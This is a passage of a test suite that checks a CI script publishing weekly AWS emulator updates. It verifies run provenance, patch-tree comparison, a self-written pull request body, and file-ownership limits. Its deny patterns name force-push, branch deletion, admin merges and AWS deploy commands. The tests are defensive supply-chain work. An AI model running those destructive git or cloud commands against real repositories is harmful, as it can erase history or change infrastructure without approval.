    expect(commands).not.toMatch(/gh pr merge|--auto\b|--admin|push[^\n]*(\s-f\b|--force|--delete)|:refs\/heads\/(mainline|main)\b/u);
    expect(publish).toContain("^refs/heads/(rovara/engine-1\\.0\\.[0-9]{1,5}|snapshot/[0-9a-f]{12}|emulator-update/engine-1\\.0\\.[0-9]{1,5})$");
    expect(publish).toContain('git -C "$1" push "$2" "$3:$ref"');
    expect(publish).toContain("not overwriting it");
    expect(publish).toContain('--label "$LABEL" --label full-ci');
    expect(publish).toContain('gh issue close "$issue"');
    expect(commands).not.toMatch(/\baws (s3|ecr|codebuild|cloudformation|sts)\b|cdk deploy/u); // the pull request body (echo lines) names the controller's AWS steps
    expect(publish).toContain("set -euo pipefail");
  });

  it("checks the run by its workflow file, repository, branch and event, and refuses a gh whose download could escape its directory", () => {
    expect(publish).toContain('gh api "repos/$CODE_REPO/actions/runs/$RUN_ID"');
    expect(publish).toContain('WORKFLOW_PATH=".github/workflows/aws-emulator-update.yml"');
    expect(publish).toContain('[ "$run_repo" = "$CODE_REPO" ]');
    expect(publish).toContain("case \"$run_event\" in schedule|workflow_dispatch) ;;");
    expect(publish).toContain("is older than 2.63.1");
    expect(publish.indexOf("is older than 2.63.1")).toBeLessThan(publish.indexOf("gh run download"));
  });

  it("derives the fork tree itself and runs no artifact code: the patch must give exactly that tree before gen -check or go vet runs", () => {
    const derived = commands.indexOf('DERIVED_TREE="$(git -C "$FORK" write-tree)"');
    const forkAm = commands.indexOf('am --quiet --3way "$ART/fork.patch"');
    const compare = commands.indexOf('[ "$(git -C "$FORK" rev-parse "HEAD^{tree}")" = "$DERIVED_TREE" ]');
    expect(derived).toBeGreaterThan(0);
    expect(derived).toBeLessThan(forkAm);
    expect(forkAm).toBeLessThan(compare);
    // the generator that makes the tree runs on the pinned fork commit, before the artifact's patch is applied
    expect(commands.indexOf('$UPDATE fork-pins --fork "$FORK" --table "$CODE/$TABLE"')).toBeLessThan(derived);
    expect(commands.indexOf('git -C "$FORK" switch --quiet --detach "$OLD_FORK"')).toBeLessThan(commands.indexOf("$UPDATE fork-pins"));
    // every run of fork code after the patch comes after the tree comparison
    for (const marker of ['-models "$SRC/services" -check', "go vet ./..."]) expect(commands.indexOf(marker), marker).toBeGreaterThan(compare);
    // the table it is derived from is checked first, and the table generator is compared before it is run
    expect(commands.indexOf('cmp -s scripts/aws-emulator/gen-service-table.ts')).toBeLessThan(commands.indexOf("gen-service-table.ts --engine-src"));
    expect(commands.indexOf("gen-service-table.ts --engine-src")).toBeLessThan(commands.indexOf("$UPDATE fork-pins"));
    // without Go only a dry run may go on
    expect(publish).toContain("EMULATOR_UPDATE_NO_GO=1 is for --dry-run only");
  });

  it("writes the pull request body itself: no text from the artifact reaches the pull request", () => {
    expect(publish).not.toMatch(/\$ART\/pr-body\.md|\$ART\/table-diff\.md/u);
    expect(publish).toContain('$UPDATE diff --old "$WORK/old-table.json" --new "$TABLE" > "$WORK/table-diff.md"');
    expect(read("scripts/aws-emulator/weekly-update.sh")).not.toContain("pr-body.md");
  });

  it("refuses a commit that changes files the update does not own, and Foundation edits beyond hashes and the Starter tag", () => {
    expect(publish).toContain("changes files the update does not own");
    expect(publish).toContain("change more than hashes and the Starter tag value");
    expect(publish).toContain("is not exactly one commit");
    expect(publish).toContain("mainline moved on; wait for the next weekly run");
  });
});
